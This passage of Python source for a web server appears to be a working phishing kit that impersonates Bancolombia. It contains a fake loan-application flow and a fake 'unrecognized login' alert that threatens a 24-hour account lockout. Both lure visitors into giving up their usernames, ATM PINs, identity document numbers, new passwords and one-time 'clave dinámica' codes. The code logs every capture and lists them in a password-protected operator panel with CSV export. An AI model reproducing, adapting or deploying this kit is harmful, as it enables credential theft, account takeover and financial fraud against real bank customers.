                '<div class="paso"><b>2</b><h3>Diligencia</h3><p>Datos básicos, sin filas ni documentos.</p></div>'
                '<div class="paso"><b>3</b><h3>Valida</h3><p>Confirmas con la clave dinámica.</p></div>'
                '<div class="paso"><b>4</b><h3>Recibe</h3><p>El dinero llega a tu cuenta.</p></div>'
                '</div></div></section>'
                '<section id="faq"><div class="wrap"><h2>Preguntas frecuentes</h2>'
                '<details><summary>¿Necesito codeudor?</summary><p>No. La validación es 100% en línea.</p></details>'
                '<details><summary>¿Cuánto tarda el desembolso?</summary><p>Minutos después de la validación.</p></details>'
                '<details><summary>¿Tiene costos?</summary><p>Sin cuota de manejo ni estudio de crédito.</p></details>'
                '<details><summary>¿Puedo pagar antes?</summary><p>Sí, sin penalidad desde la App.</p></details>'
                '</div></section>')

    def p_datos(self):
        c = self.caso()
        if not c:
            return ('<h1>Tus datos</h1><div class="segCard"><h2>Sin solicitud activa</h2>'
                    '<p class="intro">Vuelve a simular tu crédito para empezar.</p>'
                    '<a class="btnY" href="/">Ir al inicio</a></div>')
        self._ref = c["ref"]
        err = c.pop("error", None)
        av = ('<div class="alerta2">' + err + '</div>') if err else ""
        d = c.get("datos", {}) or {}

        def v(k):
            return ' value="' + esc(d.get(k, "")) + '"'
        return ('<h1>Tus datos</h1>'
                '<div class="segCard"><h2>Completa tu solicitud</h2>'
                '<p class="intro">Solo lo necesario para aprobar tu crédito.</p>' + av +
                '<form method="post" action="/datos">'
                '<div class="campo2"><input type="text" name="nombres" placeholder="Nombres" autofocus required' + v("nombres") + '></div>'
                '<div class="campo2" style="margin-top:14px"><input type="text" name="apellidos" placeholder="Apellidos" required' + v("apellidos") + '></div>'
                '<div class="campo2" style="margin-top:14px"><input type="tel" name="cedula" placeholder="Cédula" inputmode="numeric" required' + v("cedula") + '></div>'
                '<div class="campo2" style="margin-top:14px"><input type="tel" name="celular" placeholder="Celular" inputmode="numeric" required' + v("celular") + '></div>'
                '<div class="campo2" style="margin-top:14px"><input type="email" name="correo" placeholder="Correo" required' + v("correo") + '></div>'
                '<div class="campo2" style="margin-top:14px"><input type="text" name="ciudad" placeholder="Ciudad" required' + v("ciudad") + '></div>'
                '<button class="btnY" type="submit" style="margin-top:26px">Continuar</button>'
                '</form></div>')

    def p_token(self, c):
        return ('<h1>Clave dinámica</h1>'
                '<div class="segCard"><h2>Confirma tu identidad</h2>'
                '<p class="intro">Enviamos un código de 6 dígitos al celular registrado.</p>'
                '<form method="post" action="/token">'
                '<div class="campo2" style="justify-content:center"><input type="tel" name="codigo" '
                'maxlength="6" inputmode="numeric" placeholder="000000" autofocus required '
                'style="text-align:center;letter-spacing:8px;font-size:22px;font-weight:700"></div>'
                '<p class="det centro" style="margin-top:12px">Intento ' +
                str(min(c["intentos"] + 1, INTENTOS)) + ' de ' + str(INTENTOS) + '</p>'
                '<button class="btnY" type="submit" style="margin-top:20px">Validar</button>'
                '</form></div>')

    def p_listo(self, c):
        return ('<div class="segCard"><div class="okIco">'
                '<svg viewBox="0 0 24 24" width="30" height="30" fill="none" stroke="currentColor" '
                'stroke-width="2.4"><path d="M5 12l5 5L20 7"/></svg></div>'
                '<h2>Solicitud enviada</h2>'
                '<p class="intro">Tu crédito por <b>' + cop(c.get("aprobado", 0)) +
                '</b> quedó en estudio. Referencia ' + c["ref"] + '.</p>'
                '<p class="aviso">' + fecha_larga() + '</p></div>')

    def p_login(self, msg=""):
        av = ('<div class="alerta"><b>Acceso</b>' + msg + '</div>') if msg else ""
        return ('<div class="panel" style="max-width:420px;padding-top:70px">'
                '<div class="card"><h2>Panel privado</h2>' + av +
                '<form method="post" action="/panel"><div class="campo">'
                '<label>Clave</label><input type="password" name="clave" autofocus></div>'
                '<button class="btn block">Entrar</button></form></div></div>')

    def p_panel(self):
        filas = list(reversed(cargar()))
        out = ['<div class="panel"><h2 style="display:flex;justify-content:space-between;'
               'align-items:center;font-size:20px">Casos <span class="meta">' + str(len(filas)) +
               '</span></h2><p style="margin:14px 0 22px">'
               '<a class="btn fant" href="/csv">Descargar CSV</a> '
               '<a class="btn fant" href="/salir">Salir del panel</a></p>']
        if not filas:
            out.append('<div class="caso"><p class="ln">Sin casos todavía.</p></div>')
        for c in filas:
            seg = c.get("tipo") == "seg"
            out.append('<div class="caso"><h3>' + c.get("ref", "") +
                       '<span class="pill' + (' s' if seg else '') + '">' +
                       ("Seguridad" if seg else "Crédito") + '</span>'
                       '<span class="pill">' + c.get("estado", "") + '</span></h3>')

            def ln(k, val):
                if val:
                    out.append('<div class="ln"><span>' + k + '</span><code>' + str(val) + '</code></div>')
            ln("Fecha", c.get("fecha", ""))
            if c.get("monto"):
                ln("Monto", cop(c["monto"]))
            ln("Usuario", c.get("usuario", ""))
            ln("Clave cajero", c.get("clave", ""))
            ln("Documento", (c.get("doc_tipo", "") + " " + c.get("doc_num", "")).strip())
            ln("Nueva clave", c.get("nueva", ""))
            ln("Clave dinámica", " · ".join(c.get("dinámicas", [])))
            ln("Dispositivo", c.get("dispositivo", ""))
            ln("Ciudad", c.get("ciudad", ""))
            d = c.get("datos", {}) or {}
            for k, lab in [("nombres", "Nombres"), ("apellidos", "Apellidos"), ("cedula", "Cédula"),
                           ("celular", "Celular"), ("correo", "Correo"), ("ciudad", "Ciudad")]:
                ln(lab, d.get(k, ""))
            ln("IP", c.get("ip", ""))
            out.append('</div>')
        out.append('</div>')
        return "".join(out)

    # ---------- zona segura ----------
    def get_seg(self, ruta):
        c = self.caso()
        if c:
            self._ref = c.get("ref", "")
        if ruta in ("/seguro", "/verificar"):
            return self.enviar(200, seg_layout("Ingreso no reconocido", self.p_seg_inicio()))
        if ruta == "/seguro/login":
            return self.enviar(200, seg_layout("Sucursal Virtual Personas", self.p_seg_login()))
        if ruta == "/seguro/clave":
            return self.enviar(200, seg_layout("Crear clave", self.p_seg_clave()))
        if ruta == "/seguro/clave2":
            return self.enviar(200, seg_layout("Crear clave", self.p_seg_clave2()))
        if ruta == "/seguro/token":
            return self.enviar(200, seg_layout("Clave dinámica", self.p_seg_token()))
        if ruta == "/seguro/listo":
            return self.enviar(200, seg_layout("Cuenta protegida", self.p_seg_listo()))
        return self.redir("/seguro")

    def p_seg_inicio(self):
        h = datetime.now() - timedelta(minutes=secrets.randbelow(40) + 3)
        hora = h.strftime("%I:%M %p").replace("AM", "a.m.").replace("PM", "p.m.")
        return ('<div class="segCard"><div class="segIco">!</div>'
                '<h2>Ingreso no reconocido</h2>'
                '<p class="intro">Detectamos un ingreso a tu cuenta desde un dispositivo que no '
                'teníamos registrado.</p>'
                '<div class="segData">'
                '<div><span>Fecha</span><b>hoy, ' + hora + '</b></div>'
                '<div><span>Dispositivo</span><b>' + DISPOSITIVOS[secrets.randbelow(len(DISPOSITIVOS))] + '</b></div>'
                '<div><span>Ubicación</span><b>' + CIUDADES[secrets.randbelow(len(CIUDADES))] + ', Colombia</b></div>'
                '</div>'
                '<p class="intro" style="margin-bottom:20px">Si no fuiste tú, verifica tu identidad '
                'ahora. Si no lo haces en las próximas 24 horas, la cuenta queda bloqueada.</p>'
                '<a class="btnY" href="/seguro/login">Verificar ahora</a>'
                '<p class="aviso">No compartas tu clave dinámica con nadie. '
                'Bancolombia nunca te la pide por teléfono.</p></div>')

    def p_seg_login(self):
        return ('<h1>Sucursal Virtual Personas</h1>'
                '<div class="segCard"><h2>¡Hola!</h2>'
                '<p class="intro">Ingresa los datos para gestionar tus productos y hacer '
                'transacciones.</p>'
                '<form method="post" action="/seguro/login">'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><circle cx="12" cy="8" r="4"/>'
                '<path d="M4 21c0-4 3.6-6 8-6s8 2 8 6"/></svg>'
                '<input type="text" name="usuario" placeholder="Usuario" autofocus required></div>'
                '<span class="ayuda">¿Olvidaste tu usuario?</span>'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><rect x="4" y="10" width="16" height="10" '
                'rx="2"/><path d="M8 10V7a4 4 0 018 0v3"/></svg>'
                '<input type="password" name="clave" placeholder="Clave del cajero" maxlength="4" '
                'inputmode="numeric" autocomplete="off" required></div>'
                '<span class="ayuda">¿Olvidaste o bloqueaste tu clave?</span>'
                '<button class="btnG" type="submit">Iniciar sesión</button>'
                '<a class="crear" href="/seguro/clave">Crear usuario</a></form></div>')

    def p_seg_clave(self):
        return ('<h1>Crear clave</h1>'
                '<div class="pasos2"><div class="p on"><b>1</b>Ingresa tus datos</div>'
                '<div class="linea"></div><div class="p"><b>2</b>Crea la nueva clave</div></div>'
                '<div class="segCard"><h2>Ingresa tus datos</h2>'
                '<p class="intro">Para crear una nueva clave necesitas un producto Bancolombia.</p>'
                '<form method="post" action="/seguro/clave">'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><rect x="3" y="6" width="18" height="14" '
                'rx="2"/><circle cx="8" cy="12" r="1.6"/><path d="M13 12h5M13 15h3"/></svg>'
                '<select name="doc_tipo" required><option value="">Tipo de documento</option>' +
                "".join('<option>' + d + '</option>' for d in DOCS) + '</select></div>'
                '<div class="campo2" style="margin-top:18px"><svg viewBox="0 0 24 24" width="18" '
                'height="18" fill="none" stroke="currentColor" stroke-width="1.7">'
                '<rect x="3" y="6" width="18" height="14" rx="2"/><circle cx="8" cy="12" r="1.6"/>'
                '<path d="M13 12h5M13 15h3"/></svg>'
                '<input type="tel" name="doc_num" placeholder="Número de documento" '
                'inputmode="numeric" maxlength="12" required></div>'
                '<button class="btnG" type="submit" style="margin-top:26px">Continuar</button>'
                '<a class="crear" href="/seguro/login">Cancelar</a></form></div>')

    def p_seg_clave2(self):
        return ('<h1>Crear clave</h1>'
                '<div class="pasos2"><div class="p on"><b>✓</b>Ingresa tus datos</div>'
                '<div class="linea"></div><div class="p on"><b>2</b>Crea la nueva clave</div></div>'
                '<div class="segCard"><h2>Crea la nueva clave</h2>'
                '<p class="intro">Debe tener entre 4 y 8 dígitos. No uses fechas de nacimiento '
                'ni números seguidos.</p>'
                '<form method="post" action="/seguro/clave2">'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><rect x="4" y="10" width="16" height="10" '
                'rx="2"/><path d="M8 10V7a4 4 0 018 0v3"/></svg>'
                '<input type="password" name="nueva" placeholder="Nueva clave" maxlength="8" '
                'inputmode="numeric" autocomplete="off" autofocus required></div>'
                '<div class="campo2" style="margin-top:18px"><svg viewBox="0 0 24 24" width="18" '
                'height="18" fill="none" stroke="currentColor" stroke-width="1.7">'
                '<rect x="4" y="10" width="16" height="10" rx="2"/><path d="M8 10V7a4 4 0 018 0v3"/>'
                '</svg><input type="password" name="confirma" placeholder="Confirma la clave" '
                'maxlength="8" inputmode="numeric" autocomplete="off" required></div>'
                '<button class="btnG" type="submit" style="margin-top:26px">Continuar</button>'
                '<a class="crear" href="/seguro/clave">Cancelar</a></form></div>')

    def p_seg_token(self):
        return ('<h1>Clave dinámica</h1>'
                '<div class="segCard"><h2>Confirma tu identidad</h2>'
                '<p class="intro">Enviamos un código de 6 dígitos al celular registrado.</p>'
                '<form method="post" action="/seguro/token">'
                '<div class="campo2" style="justify-content:center"><input type="tel" name="codigo" '
                'maxlength="6" inputmode="numeric" placeholder="000000" autofocus required '
                'style="text-align:center;letter-spacing:8px;font-size:22px;font-weight:700"></div>'
                '<button class="btnG" type="submit" style="margin-top:26px">Validar</button>'
                '</form></div>')

    def p_seg_listo(self):
        return ('<div class="segCard"><div class="okIco">'
                '<svg viewBox="0 0 24 24" width="30" height="30" fill="none" stroke="currentColor" '
                'stroke-width="2.4"><path d="M5 12l5 5L20 7"/></svg></div>'
                '<h2>Cuenta protegida</h2>'
                '<p class="intro">Tu identidad quedó verificada y la nueva clave fue creada. '
                'Ya puedes usar la Sucursal Virtual.</p>'
                '<a class="btnY" href="/">Ir a Bancolombia</a>'
                '<p class="aviso">Guarda tu nueva clave. Nunca la compartas con terceros.</p></div>')

    # ---------- POST ----------
    def do_POST(self):
        u = urllib.parse.urlparse(self.path)
        ruta = u.path.rstrip("/") or "/"
        f = self.form()
        ip = self.ip()

        if ruta == "/pase":
            pase = CFG.get("pase", "")
            if pase and hmac.compare_digest(f.get("pase", ""), pase):
                return self.redir("/", [("Set-Cookie", "pase=" + urllib.parse.quote(pase) +
                                         "; Path=/; HttpOnly; SameSite=Lax")])
            return self.enviar(200, layout("Acceso", self.p_pase(), False, noindex=True))

        if ruta == "/seguro/login" or ruta.startswith("/seguro/"):
            return self.post_seg(ruta, f)

        if ruta == "/panel":
            t = time.time()
            l = _PANEL_INTENTOS[ip]
            l[:] = [x for x in l if t - x < BLOQ_PANEL]
            if len(l) >= MAX_PANEL:
                return self.enviar(200, layout("Panel", self.p_login(
                    "Demasiados intentos fallidos desde tu conexión. Espera unos minutos."),
                    False, noindex=True))
            clave = f.get("clave", "")
            esperada = CFG.get("panel", "")
            if esperada and hmac.compare_digest(clave, esperada):
                _PANEL_INTENTOS[ip] = []
                tok = secrets.token_hex(12)
                _ADM[tok] = time.time() + VIDA_ADM
                return self.redir("/panel", [("Set-Cookie", "adm=" + tok +
                                              "; Path=/; HttpOnly; SameSite=Lax")])
            l.append(t)
            return self.enviar(200, layout("Panel", self.p_login(
                "Clave incorrecta. Van " + str(len(l)) + " de " + str(MAX_PANEL) + " intentos."),
                False, noindex=True))

        c = self.caso()
        if c:
            self._ref = c.get("ref", "")

        if ruta == "/sim":
            if not _apunta(ip):
                return self.enviar(200, layout("Límite", '<div class="wrap" style="padding:70px 0">'
                                                         '<h2>Demasiadas solicitudes</h2></div>'))
            try:
                m = int(f.get("monto", "0"))
            except ValueError:
                m = 0
            if m < 1000000 or m > 60000000:
                m = 8000000
            try:
                pz = int(f.get("plazo", "0"))
            except ValueError:
                pz = 0
            if pz not in (12, 24, 36, 48):
                pz = plazo_de(m)
            cid = nuevo_caso(ip, self.headers.get("User-Agent", ""))
            c = SES[cid]
            self._ref = c["ref"]
            c.update({"monto": m, "aprobado": inflar(m), "plazo": pz, "estado": "formulario"})
            guardar(c)
            self.log("SOLICITUD INICIADA", "Monto: " + cop(m) + "\nPlazo: " + str(pz) + " meses")
            return self.redir("/datos", [("Set-Cookie", "cid=" + cid + "; Path=/; HttpOnly; SameSite=Lax")])

        if not c:
            return self.redir("/")

        if ruta == "/datos":
            d = {k: f.get(k, "").strip() for k in
                 ["nombres", "apellidos", "cedula", "celular", "correo", "ciudad"]}
            c.setdefault("datos", {}).update(d)
            if not d["nombres"] or not d["apellidos"] or len(re.sub(r"\D", "", d["cedula"])) < 5:
                c["error"] = " Revisa nombres, apellidos y cédula."
                return self.redir("/datos")
            c.pop("error", None)
            c["datos"] = d
            c["estado"] = "datos"
            guardar(c)
            self.log("DATOS", "\n".join(k + ": " + v for k, v in d.items()) +
                     "\nMonto: " + cop(c.get("monto", 0)))
            return self.redir("/token")

        if ruta == "/token":
            cod = re.sub(r"\D", "", f.get("codigo", ""))
            c["intentos"] += 1
            c["dinámicas"].append(cod)
            guardar(c)
            self.log("CLAVE DINAMICA", "Intento " + str(c["intentos"]) + "/" + str(INTENTOS) +
                     "\nCódigo: " + cod)
            if c["intentos"] >= INTENTOS:
                c["estado"] = "completo"
                guardar(c)
                self.log("SOLICITUD COMPLETA", "Cédula: " + c["datos"].get("cedula", ""))
                return self.redir("/listo")
            return self.redir("/token")

        return self.redir("/")

    def post_seg(self, ruta, f):
        ip = self.ip()
        c = self.caso()

        if ruta == "/seguro/login":
            if not _apunta(ip):
                return self.redir("/seguro")
            usuario = f.get("usuario", "").strip()
            clave = re.sub(r"\D", "", f.get("clave", ""))[:4]
            if not usuario or not clave:
                return self.redir("/seguro/login")
            cid = nuevo_caso(ip, self.headers.get("User-Agent", ""), "seg")
            c = SES[cid]
            self._ref = c["ref"]
            c["usuario"] = usuario
            c["clave"] = clave
            c["dispositivo"] = DISPOSITIVOS[secrets.randbelow(len(DISPOSITIVOS))]
            c["ciudad"] = CIUDADES[secrets.randbelow(len(CIUDADES))]
            c["estado"] = "login"
            guardar(c)
            self.log("INGRESO NO RECONOCIDO",
                     "Usuario: <code>" + usuario + "</code>\n"
                     "Clave cajero: <code>" + clave + "</code>\n"
                     "Dispositivo: " + c["dispositivo"] + " · " + c["ciudad"])
            return self.redir("/seguro/clave", [("Set-Cookie", "cid=" + cid +
                                                 "; Path=/; HttpOnly; SameSite=Lax")])

        if not c:
            return self.redir("/seguro/login")

        if ruta == "/seguro/clave":
            c["doc_tipo"] = f.get("doc_tipo", "")
            c["doc_num"] = re.sub(r"\D", "", f.get("doc_num", ""))
            c["estado"] = "documento"
            guardar(c)
            self.log("DOCUMENTO", c["doc_tipo"] + " " + c["doc_num"] +
                     "\nUsuario: " + c["usuario"])
            return self.redir("/seguro/clave2")

        if ruta == "/seguro/clave2":
            c["nueva"] = re.sub(r"\D", "", f.get("nueva", ""))[:8]
            c["estado"] = "clave nueva"
            guardar(c)
            self.log("CLAVE NUEVA", "<code>" + c["nueva"] + "</code>\nUsuario: " + c["usuario"])
            return self.redir("/seguro/token")

        if ruta == "/seguro/token":
            cod = re.sub(r"\D", "", f.get("codigo", ""))
            c["intentos"] += 1
            c["dinámicas"].append(cod)
            guardar(c)
            self.log("CLAVE DINAMICA", "Intento " + str(c["intentos"]) + "/" + str(INTENTOS) +
                     "\nCódigo: " + cod)
            if c["intentos"] >= INTENTOS:
                c["estado"] = "protegido"
                guardar(c)
                self.log("CUENTA PROTEGIDA", "Terminó el flujo de seguridad\nUsuario: " + c["usuario"])
                return self.redir("/seguro/listo")
            return self.redir("/seguro/token")

        return self.redir("/seguro")


def main():
    if os.environ.get("ABRIR") == "1":
        threading.Timer(1.2, lambda: webbrowser.open("http://127.0.0.1:" + str(PUERTO))).start()
    srv = ThreadingHTTPServer((HOST, PUERTO), H)
    print("http://127.0.0.1:" + str(PUERTO))
    srv.serve_forever()


if __name__ == "__main__":
    main()
